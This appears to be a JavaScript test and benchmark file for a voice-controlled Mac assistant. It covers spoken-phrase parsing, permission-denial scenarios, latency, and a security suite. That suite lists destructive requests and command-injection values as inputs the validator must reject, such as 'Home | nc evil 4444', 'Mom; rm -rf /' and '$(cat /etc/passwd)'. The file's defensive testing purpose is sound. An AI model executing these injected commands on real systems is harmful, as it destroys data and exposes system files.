/** Wave 2 Deep Skill Mastery, Messy Voice-to-Text, Chaos/Permission-Denial, Adversarial Security & Latency Benchmark. */

import fs from "node:fs";
import path from "node:path";
import { spawn } from "node:child_process";
import { withServer } from "../tests/helpers.js";
import { createMacTrainingRoom } from "./mac-training-room.js";
import { parseComputerCommands, validateCommand, detectGuardedRequest } from "../src/helper.js";
import { cleanTranscript } from "../src/transcript.js";

function cookieJar() {
  let cookie = "";
  return {
    async fetch(url, opts = {}) {
      const headers = { ...(opts.headers || {}) };
      if (cookie) headers.cookie = cookie;
      const r = await fetch(url, { ...opts, headers });
      const sc = r.headers.get("set-cookie");
      if (sc) cookie = sc.split(";")[0];
      return r;
    },
  };
}

/** Suite A: 105+ Messy Spoken Voice-to-Text Phrasings (parser + transcript cleaner). */
export function runVoicePhrasingSuite() {
  const cases = [
    // Fillers & polite lead-ins
    ["uh hey JJ can you open Safari please", "open_app", (c) => c[0].args.app === "Safari"],
    ["um like go ahead and turn on dark mode", "appearance", (c) => c[0].args.feature === "dark_mode" && c[0].args.value === "on"],
    ["hey JJ uh could you please switch to light mode real quick", "appearance", (c) => c[0].args.feature === "dark_mode" && c[0].args.value === "off"],
    ["yo JJ just turn the volume up please", "volume", (c) => c[0].args.mode === "up"],
    ["okay jay jay can you mute the sound for me", "volume", (c) => c[0].args.mode === "mute"],
    ["hey dj go ahead and unmute the volume", "volume", (c) => c[0].args.mode === "unmute"],
    ["uh set the volume to 40 percent please", "volume", (c) => c[0].args.mode === "set" && c[0].args.level === 40],
    ["hey JJ like take a screenshot real quick", "screenshot", () => true],
    ["um lock my laptop please", "lock_screen", () => true],
    ["hey JJ can you check my battery level", "battery", (c) => c[0].args.op === "status"],
    ["go ahead and keep my mac awake", "battery", (c) => c[0].args.op === "keep_awake" && c[0].args.value === "on"],
    ["uh stop keeping my mac awake", "battery", (c) => c[0].args.op === "keep_awake" && c[0].args.value === "off"],
    ["hey JJ can you put my display to sleep", "battery", (c) => c[0].args.op === "sleep_display"],

    // STT split words & homophones: Messages, FaceTime, YouTube, Spotify, Calculator, Notes
    ["open message is", "open_app", (c) => c[0].args.app === "Messages"],
    ["hey JJ pull up mess ages", "open_app", (c) => c[0].args.app === "Messages"],
    ["can you launch face time", "open_app", (c) => c[0].args.app === "FaceTime"],
    ["uh open you tube please", "open_url", (c) => c[0].args.url.includes("youtube.com")],
    ["go ahead and open spot if i", "open_app", (c) => c[0].args.app === "Spotify"],
    ["hey JJ open cal cu lator", "open_app", (c) => c[0].args.app === "Calculator"],
    ["launch mine craft", "open_app", (c) => c[0].args.app === "Minecraft"],
    ["open row blocks", "open_app", (c) => c[0].args.app === "Roblox"],
    ["take a screen shot", "screenshot", () => true],
    ["open what's app", "open_app", (c) => c[0].args.app === "WhatsApp"],

    // STT split words: Wi-Fi ("wi fi", "why fi", "wife i")
    ["check my wi fi status", "wifi", (c) => c[0].args.op === "status"],
    ["uh turn on why fi", "wifi", (c) => c[0].args.op === "on"],
    ["turn off wi fi real quick", "wifi", (c) => c[0].args.op === "off"],
    ["scan nearby wi fi networks", "wifi", (c) => c[0].args.op === "list_networks"],
    ["connect to why fi School-WiFi", "wifi", (c) => c[0].args.op === "connect" && c[0].args.ssid === "School-WiFi"],
    ["what's my wi fi ip address", "wifi", (c) => c[0].args.op === "ip_info"],
    ["open wi fi settings", "wifi", (c) => c[0].args.op === "open_settings"],

    // STT split words: AirPlay ("air play")
    ["check air play status", "airplay", (c) => c[0].args.op === "status"],
    ["hey JJ air play to Living Room TV", "airplay", (c) => c[0].args.op === "connect" && c[0].args.device === "Living Room TV"],
    ["uh switch air play audio to Bedroom Apple TV", "airplay", (c) => c[0].args.op === "audio" && c[0].args.device === "Bedroom Apple TV"],
    ["stop air play please", "airplay", (c) => c[0].args.op === "disconnect"],
    ["open the air play menu", "airplay", (c) => c[0].args.op === "open_menu"],

    // STT split words: Bluetooth ("blue tooth")
    ["check blue tooth status", "bluetooth", (c) => c[0].args.op === "status"],
    ["list my blue tooth devices", "bluetooth", (c) => c[0].args.op === "list_devices"],
    ["turn on blue tooth", "bluetooth", (c) => c[0].args.op === "on"],
    ["turn off blue tooth", "bluetooth", (c) => c[0].args.op === "off"],
    ["toggle blue tooth", "bluetooth", (c) => c[0].args.op === "toggle"],
    ["connect my AirPods Pro over blue tooth", "bluetooth", (c) => c[0].args.op === "connect" && c[0].args.device === "AirPods Pro"],
    ["disconnect Magic Mouse from blue tooth", "bluetooth", (c) => c[0].args.op === "disconnect" && c[0].args.device === "Magic Mouse"],
    ["open blue tooth settings", "bluetooth", (c) => c[0].args.op === "open_settings"],

    // STT split words: iPhone Mirroring ("eye phone mirroring", "i phone mirroring")
    ["open eye phone mirroring", "iphone_mirroring", (c) => c[0].args.op === "open"],
    ["open i phone mirroring in the background", "iphone_mirroring", (c) => c[0].args.op === "open" && c[0].args.background === true],
    ["is eye phone mirroring running", "iphone_mirroring", (c) => c[0].args.op === "status"],
    ["put eye phone mirroring on the invisible screen", "iphone_mirroring", (c) => c[0].args.op === "move_to_virtual_display"],
    ["slide i phone mirroring to my main screen", "iphone_mirroring", (c) => c[0].args.op === "slide_to_main"],
    ["close eye phone mirroring", "iphone_mirroring", (c) => c[0].args.op === "close"],
    ["open i phone mirroring settings", "iphone_mirroring", (c) => c[0].args.op === "open_settings"],

    // STT split words: Shortcuts & Brightness & Night Shift
    ["list my short cuts", "shortcuts", (c) => c[0].args.op === "list"],
    ["run the Good Morning short cut", "shortcuts", (c) => c[0].args.op === "run" && c[0].args.name === "Good Morning"],
    ["turn bright ness up", "appearance", (c) => c[0].args.feature === "brightness" && c[0].args.value === "up"],
    ["make the bright ness lower", "appearance", (c) => c[0].args.feature === "brightness" && c[0].args.value === "down"],
    ["toggle dark mode", "appearance", (c) => c[0].args.feature === "dark_mode" && c[0].args.value === "toggle"],
    ["is dark mode on", "appearance", (c) => c[0].args.feature === "dark_mode" && c[0].args.value === "status"],
    ["open night shift settings", "appearance", (c) => c[0].args.feature === "night_shift"],

    // Invisible / hidden / fake / virtual screen phrasings
    ["create an invisible screen", "virtual_display", (c) => c[0].args.op === "create"],
    ["make a hidden screen please", "virtual_display", (c) => c[0].args.op === "create"],
    ["start a fake display", "virtual_display", (c) => c[0].args.op === "create"],
    ["is the invisible screen running", "virtual_display", (c) => c[0].args.op === "status"],
    ["close the invisible screen", "virtual_display", (c) => c[0].args.op === "destroy"],
    ["turn off the fake screen", "virtual_display", (c) => c[0].args.op === "destroy"],
    ["list my displays", "virtual_display", (c) => c[0].args.op === "list_displays"],
    ["what windows are open", "list_windows", () => true],
    ["move Safari to the invisible screen", "move_window_to_display", (c) => c[0].args.app === "Safari" && c[0].args.display === "virtual"],
    ["put Notes on the hidden screen", "move_window_to_display", (c) => c[0].args.app === "Notes" && c[0].args.display === "virtual"],
    ["slide Safari over to my main screen", "slide_window_to_main", (c) => c[0].args.app === "Safari"],
    ["bring Notes back to my laptop screen", "slide_window_to_main", (c) => c[0].args.app === "Notes"],
    ["tile Safari to the left", "tile_window", (c) => c[0].args.app === "Safari" && c[0].args.position === "left"],
    ["tile Notes on the right", "tile_window", (c) => c[0].args.app === "Notes" && c[0].args.position === "right"],
    ["maximize Chrome", "tile_window", (c) => c[0].args.app === "Chrome" && c[0].args.position === "maximize"],

    // Messages phrasings (draft vs explicit send)
    ["hey JJ draft a message to Mom saying I'll be home at 5", "messages", (c) => c.length === 1 && c[0].args.op === "draft" && c[0].args.to === "Mom"],
    ["uh write a text to +1-555-0199 saying On my way!", "messages", (c) => c.length === 1 && c[0].args.op === "draft" && c[0].args.to === "+1-555-0199"],
    ["compose an eye message to mom@example.com saying dinner at 6", "messages", (c) => c.length === 1 && c[0].args.op === "draft" && c[0].args.to === "mom@example.com"],
    ["hey JJ uh draft a message to Mom saying I'll be home at 5 and click send", "messages", (c) => c.length === 2 && c[0].args.op === "draft" && c[1].args.op === "send" && c[1].args.explicit_send === true],
    ["write a text to Alex saying ready now and then hit send", "messages", (c) => c.length === 2 && c[1].args.op === "send" && c[1].args.explicit_send === true],
    ["go ahead and click send", "messages", (c) => c.length === 1 && c[0].args.op === "send" && c[0].args.explicit_send === true],
    ["press send please", "messages", (c) => c.length === 1 && c[0].args.op === "send" && c[0].args.explicit_send === true],
    ["send that message please", "messages", (c) => c.length === 1 && c[0].args.op === "send" && c[0].args.explicit_send === true],
    ["send the draft", "messages", (c) => c.length === 1 && c[0].args.op === "send" && c[0].args.explicit_send === true],

    // Multi-step spoken chains
    ["uh turn on wi fi and open you tube", "wifi", (c) => c.length === 2 && c[0].action === "wifi" && c[1].action === "open_url"],
    ["hey JJ put Safari on the invisible screen and air play it to the Living Room TV", "virtual_display", (c) => c.some((x) => x.action === "virtual_display") && c.some((x) => x.action === "airplay" && x.args.device === "Living Room TV")],
    ["open you tube on the invisible screen and air play it to the Living Room TV", "virtual_display", (c) => c.some((x) => x.action === "open_url") && c.some((x) => x.action === "airplay")],
    ["put Safari on the fake screen, then slide it over", "virtual_display", (c) => c.some((x) => x.action === "slide_window_to_main" && x.args.app === "Safari")],
    ["turn on wi fi, open Safari on the invisible screen, and air play it to the Bedroom Apple TV", "wifi", (c) => c[0].action === "wifi" && c.at(-1).action === "airplay" && c.at(-1).args.device === "Bedroom Apple TV"],

    // Focus, Nearby Devices, Media, System Info, Clipboard, Finder, Apps
    ["turn on Do Not Disturb", "focus", (c) => c[0].args.op === "run_shortcut"],
    ["open Focus settings", "settings", (c) => c[0].args.pane === "focus"],
    ["focus status", "focus", (c) => c[0].args.op === "status"],
    ["open Control Nearby Devices", "nearby_devices", (c) => c[0].args.op === "open"],
    ["how does Control Nearby Devices work", "nearby_devices", (c) => c[0].args.op === "guide"],
    ["next song please", "media", (c) => c[0].args.op === "next"],
    ["skip this track", "media", (c) => c[0].args.op === "next"],
    ["previous song", "media", (c) => c[0].args.op === "previous"],
    ["what song is playing", "media", (c) => c[0].args.op === "status"],
    ["pause the music", "play_pause", () => true],
    ["system info", "system_info", (c) => c[0].args.op === "summary"],
    ["what macos version am i on", "system_info", (c) => c[0].args.op === "version"],
    ["what app is active", "system_info", (c) => c[0].args.op === "frontmost"],
    ["how much memory is free", "system_info", (c) => c[0].args.op === "memory"],
    ["what apps are open", "list_apps", () => true],
    ["open Finder", "open_finder", () => true],
    ["copy hello world to clipboard", "clipboard_set", (c) => c[0].args.text === "hello world"],
    ["send a notification", "notify", () => true],
    ["open tinkercad.com", "open_url", (c) => c[0].args.url.includes("tinkercad.com")],
  ];

  const failed = [];
  for (const [phrase, expectFirstAction, check] of cases) {
    const cleaned = cleanTranscript(phrase);
    const cmds = parseComputerCommands(cleaned);
    if (!cmds.length || cmds[0].action !== expectFirstAction || !check(cmds)) {
      failed.push({ phrase, cleaned, got: cmds });
    }
  }
  return { total: cases.length, passed: cases.length - failed.length, failed };
}

/** Suite C-part1: 36 Adversarial Security Tests (must be 100% blocked or rejected). */
export function runAdversarialSecuritySuite() {
  const blockedPhrases = [
    // Deletes & removals
    ["delete my Downloads folder", "delete"],
    ["delete all files on Desktop", "delete"],
    ["remove Safari app", "delete"],
    ["uninstall Chrome application", "delete"],
    ["erase my Documents folder", "delete"],
    ["trash my photos", "delete"],
    ["empty the trash", "delete"],
    ["wipe my disk", "delete"],
    ["please delete notes.txt", "delete"],
    ["rm -rf ~/Desktop", "delete"],
    ["open Safari and delete my Downloads", "delete"],
    ["turn on Wi-Fi and remove my photos", "delete"],
    // Downloads
    ["download the stl file from Tinkercad", "download"],
    ["download https://example.com/app.dmg", "download"],
    ["download the installer from the internet", "download"],
    ["save the .pkg file from the internet", "download"],
    ["download malware.zip", "download"],
    ["open Safari and download report.zip", "download"],
    // Unasked sends
    ["send a message to Mom", "send"],
    ["text Dad that I'm late", "send"],
    ["email Alex about homework", "send"],
    ["send an email to Sarah", "send"],
    ["reply to Mom's text", "send"],
  ];

  const invalidCmds = [
    { action: "messages", args: { op: "send", to: "Mom", body: "hi" } }, // missing explicit_send
    { action: "messages", args: { op: "send", to: "Mom", body: "hi", explicit_send: false } },
    { action: "messages", args: { op: "draft", to: "Mom; rm -rf /", body: "hi" } },
    { action: "messages", args: { op: "draft", to: "Mom$(whoami)", body: "hi" } },
    { action: "messages", args: { op: "draft", to: "Mom", body: "hi `id`" } },
    { action: "messages", args: { op: "draft", to: "Mom", body: "hi $(cat /etc/passwd)" } },
    { action: "messages", args: { op: "draft", to: "Mom", body: "hi; rm -rf ~" } },
    { action: "wifi", args: { op: "connect", ssid: "Home; id" } },
    { action: "wifi", args: { op: "connect", ssid: "Home | nc evil 4444" } },
    { action: "wifi", args: { op: "connect", ssid: "Home && rm -rf /" } },
    { action: "wifi", args: { op: "connect", ssid: "Home$(id)" } },
    { action: "airplay", args: { op: "connect", device: "TV`whoami`" } },
    { action: "bluetooth", args: { op: "connect", device: "Pods; rm -rf /" } },
    { action: "shortcuts", args: { op: "run", name: "Good Morning\nrm -rf /" } },
    { action: "open_app", args: { app: "Safari; id" } },
    { action: "open_url", args: { url: "javascript:alert(1)" } },
    { action: "open_url", args: { url: "file:///etc/passwd" } },
  ];

  const failed = [];
  for (const [phrase, expectKind] of blockedPhrases) {
    const k = detectGuardedRequest(cleanTranscript(phrase));
    if (k !== expectKind) failed.push({ name: "guard: " + phrase, error: "expected " + expectKind + ", got " + k });
  }
  for (const cmd of invalidCmds) {
    const v = validateCommand(cmd);
    if (v !== null) failed.push({ name: "validate: " + JSON.stringify(cmd), error: "expected null, got " + JSON.stringify(v) });
  }
  const total = blockedPhrases.length + invalidCmds.length;
  return { total, passed: total - failed.length, failed };
}

/** Suite B + C-part2 + D: Stateful 28+ Capability Mastery, Permission-Denial Chaos, Rapid Burst & Latency Benchmark. */
export async function runWave2StatefulSuite() {
  const aiStub = {
    status: async () => ({ online: true, model: "sim-llm" }),
    async *chatStream() { yield "LLM_FALLBACK"; },
  };
  const srv = await withServer({ ai: aiStub });
  const room = createMacTrainingRoom();
  const jar = cookieJar();
  let helperProc = null;

  async function startHelper(token) {
    const dl = await jar.fetch(srv.base + "/api/helper/download?os=mac&token=" + token);
    const body = await dl.text();
    const scriptPath = path.join(room.dir, "JJ-PA-Helper.command");
    fs.writeFileSync(scriptPath, body, { mode: 0o755 });
    const proc = spawn("bash", [scriptPath], { env: room.env(), stdio: ["ignore", "pipe", "pipe"] });
    let log = "";
    proc.stdout.on("data", (d) => { log += d.toString(); });
    proc.stderr.on("data", (d) => { log += d.toString(); });
    for (let i = 0; i < 40; i++) {
      const st = await (await jar.fetch(srv.base + "/api/helper/status")).json();
      if (st.connected) return { proc, getLog: () => log };
      await new Promise((r) => setTimeout(r, 100));
    }
    throw new Error("Helper did not connect: " + log);
  }

  async function say(message, source = "voice") {
    const t0 = performance.now();
    const r = await jar.fetch(srv.base + "/api/chat", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ message, source, device: "desktop" }),
    });
    const lines = (await r.text()).trim().split("\n").map((l) => JSON.parse(l));
    const done = lines.find((l) => l.type === "done") || lines.at(-1);
    done._ms = Math.round(performance.now() - t0);
    return done;
  }

  const results = [];
  async function scenario(name, fn) {
    try { await fn(); results.push({ name, ok: true }); }
    catch (err) { results.push({ name, ok: false, error: String(err.message || err) }); }
  }
  const ok = (cond, msg) => { if (!cond) throw new Error(msg || "assertion failed"); };
  const latencies = [];

  try {
    const sess = await (await jar.fetch(srv.base + "/api/helper/session", { method: "POST" })).json();
    helperProc = await startHelper(sess.token);

    // 1. All 15 friendly Settings panes
    const panes = [
      ["open Wi-Fi settings", "com.apple.wifi-settings-extension"],
      ["open Bluetooth settings", "com.apple.BluetoothSettings"],
      ["open Displays settings", "com.apple.Displays-Settings.extension"],
      ["open Sound settings", "com.apple.Sound-Settings.extension"],
      ["open Accessibility settings", "com.apple.Accessibility-Settings.extension"],
      ["open Privacy settings", "com.apple.settings.PrivacySecurity.extension"],
      ["open Battery settings", "com.apple.Battery-Settings.extension"],
      ["open Notifications settings", "com.apple.Notifications-Settings.extension"],
      ["open Focus settings", "com.apple.Focus-Settings.extension"],
      ["open General settings", "com.apple.systempreferences.GeneralSettings"],
      ["open Keyboard settings", "com.apple.Keyboard-Settings.extension"],
      ["open Trackpad settings", "com.apple.Trackpad-Settings.extension"],
      ["open Sharing settings", "com.apple.Sharing-Settings.extension"],
      ["open Desktop & Dock settings", "com.apple.Desktop-Settings.extension"],
      ["open iPhone Mirroring settings", "com.apple.Desktop-Settings.extension"],
    ];
    for (const [phrase, ext] of panes) {
      await scenario("settings pane: " + phrase, async () => {
        room.updateState((s) => { s.openedPanes = []; });
        const d = await say(phrase);
        ok(d.computer_control?.ok, d.reply);
        ok(room.readState().openedPanes.includes(ext), "opened=" + JSON.stringify(room.readState().openedPanes));
      });
    }

    // 2. Messages full mastery: phone, email, emoji, replace draft, explicit send
    await scenario("messages: draft to phone number + emoji, then replace draft, then explicit send", async () => {
      const d1 = await say("draft a message to +1-555-0199 saying On my way 🚗");
      ok(d1.computer_control?.ok && room.readState().messages.draft?.to === "+1-555-0199", d1.reply);
      const d2 = await say("draft a message to mom@example.com saying Be there in 5!");
      ok(d2.computer_control?.ok && room.readState().messages.draft?.to === "mom@example.com", d2.reply);
      const before = room.readState().messages.sent.length;
      const d3 = await say("go ahead and click send");
      ok(d3.computer_control?.ok && room.readState().messages.sent.length === before + 1, d3.reply);
      ok(room.readState().messages.sent.at(-1).to === "mom@example.com", "wrong recipient sent");
    });

    // 3. Bluetooth fallback when blueutil is missing
    await scenario("bluetooth: graceful fallback when blueutil is not installed", async () => {
      room.updateState((s) => { s.hasBlueutil = false; });
      const d1 = await say("turn bluetooth off");
      ok(d1.computer_control?.ok && /Bluetooth settings/i.test(d1.reply), d1.reply);
      const d2 = await say("connect AirPods Pro over bluetooth");
      ok(d2.computer_control?.ok, d2.reply);
      room.updateState((s) => { s.hasBlueutil = true; });
    });

    // 4. Window tiling (left, right, maximize) + list_windows while YouTube stays on main display
    await scenario("windows: list_windows + tile left/right/maximize", async () => {
      await say("open Safari");
      const lw = await say("what windows are open");
      ok(lw.computer_control?.ok && /Google Chrome/.test(lw.reply), lw.reply);
      const tl = await say("tile Safari to the left");
      ok(tl.computer_control?.ok, tl.reply);
      let sw = room.readState().windows.find((w) => w.app === "Safari");
      ok(sw && sw.x === 0 && sw.width === 720, "left=" + JSON.stringify(sw));
      const tr = await say("tile Safari to the right");
      ok(tr.computer_control?.ok, tr.reply);
      sw = room.readState().windows.find((w) => w.app === "Safari");
      ok(sw && sw.x === 720 && sw.width === 720, "right=" + JSON.stringify(sw));
      const tm = await say("maximize Safari");
      ok(tm.computer_control?.ok, tm.reply);
      sw = room.readState().windows.find((w) => w.app === "Safari");
      ok(sw && sw.width === 1440, "max=" + JSON.stringify(sw));
    });

    // 5. Appearance extras: dark_toggle, dark_status, night_shift; Battery: sleep_display; Lock screen; Notify
    await scenario("appearance: toggle, status, night shift", async () => {
      const st0 = room.readState().darkMode;
      const t = await say("toggle dark mode");
      ok(t.computer_control?.ok && room.readState().darkMode === !st0, t.reply);
      const ds = await say("is dark mode on");
      ok(ds.computer_control?.ok && /Dark mode/i.test(ds.reply), ds.reply);
      const ns = await say("open night shift settings");
      ok(ns.computer_control?.ok, ns.reply);
    });
    await scenario("battery sleep_display + lock_screen + notify", async () => {
      const sl = await say("put my display to sleep");
      ok(sl.computer_control?.ok && room.readState().displayAsleep === true, sl.reply);
      const lk = await say("lock my screen");
      ok(lk.computer_control?.ok, lk.reply);
      const nt = await say("send a notification");
      ok(nt.computer_control?.ok && room.readState().notifications.length >= 1, nt.reply);
    });

    // 6. Permission-denial chaos tests (Accessibility denied, Screen Recording denied)
    await scenario("chaos: Accessibility denied returns clear System Settings guidance", async () => {
      room.updateState((s) => { s.accessibilityAllowed = false; });
      const d = await say("draft a message to Mom saying hi");
      ok(d.computer_control && d.computer_control.ok === false, d.reply);
      ok(/Accessibility/i.test(d.reply) && /System Settings/i.test(d.reply), "cryptic: " + d.reply);
      room.updateState((s) => { s.accessibilityAllowed = true; });
    });
    await scenario("chaos: Screen Recording denied returns clear System Settings guidance", async () => {
      room.updateState((s) => { s.screenRecordingAllowed = false; });
      const d = await say("take a screenshot");
      ok(d.computer_control && d.computer_control.ok === false, d.reply);
      ok(/Screen Recording/i.test(d.reply) && /System Settings/i.test(d.reply), "cryptic: " + d.reply);
      room.updateState((s) => { s.screenRecordingAllowed = true; });
    });

    // 7. 10-command rapid burst + latency benchmark (20 fast-path commands)
    await scenario("stress: 10-command rapid burst + 20-command fast-path latency benchmark", async () => {
      const fastCmds = [
        "set volume to 60", "turn volume up", "turn volume down", "mute volume", "unmute volume",
        "wifi status", "what's my Wi-Fi IP address", "battery level", "macos version", "what app is active",
        "turn on dark mode", "turn off dark mode", "open Calculator", "open Finder", "what apps are open",
        "bluetooth status", "list shortcuts", "AirPlay status", 'copy "latency-test" to clipboard', "system info",
      ];
      for (const cmd of fastCmds) {
        const d = await say(cmd);
        ok(d.computer_control?.ok, cmd + " failed: " + d.reply);
        latencies.push(d._ms);
      }
    });
  } finally {
    if (helperProc?.proc) { try { helperProc.proc.kill("SIGTERM"); } catch {} }
    await srv.close();
    room.cleanup();
  }

  latencies.sort((a, b) => a - b);
  const avgMs = latencies.length ? Math.round(latencies.reduce((a, b) => a + b, 0) / latencies.length) : 0;
  const p95Ms = latencies.length ? latencies[Math.min(latencies.length - 1, Math.floor(latencies.length * 0.95))] : 0;
  const passed = results.filter((r) => r.ok).length;
  const failed = results.filter((r) => !r.ok);
  return { total: results.length, passed, failed, latency: { count: latencies.length, avgMs, p95Ms, minMs: latencies[0] || 0, maxMs: latencies.at(-1) || 0 } };
}

if (import.meta.url === "file://" + process.argv[1]) {
  const a = runVoicePhrasingSuite();
  const c = runAdversarialSecuritySuite();
  const b = await runWave2StatefulSuite();
  console.log(`SUITE A (Voice/STT Phrasings): ${a.passed}/${a.total} passed, ${a.failed.length} failed`);
  for (const f of a.failed) console.log("  A-FAIL:", JSON.stringify(f.phrase), "cleaned=", JSON.stringify(f.cleaned), "got=", JSON.stringify(f.got));
  console.log(`SUITE C (Adversarial Security): ${c.passed}/${c.total} passed, ${c.failed.length} failed`);
  for (const f of c.failed) console.log("  C-FAIL:", f.name, "=>", f.error);
  console.log(`SUITE B (Stateful Mastery + Chaos): ${b.passed}/${b.total} passed, ${b.failed.length} failed`);
  for (const f of b.failed) console.log("  B-FAIL:", f.name, "=>", f.error);
  console.log("LATENCY BENCHMARK:", JSON.stringify(b.latency));
  const total = a.total + c.total + b.total;
  const passed = a.passed + c.passed + b.passed;
  console.log(`WAVE 2 TOTAL: ${passed}/${total} passed`);
  process.exit(passed === total ? 0 : 1);
}
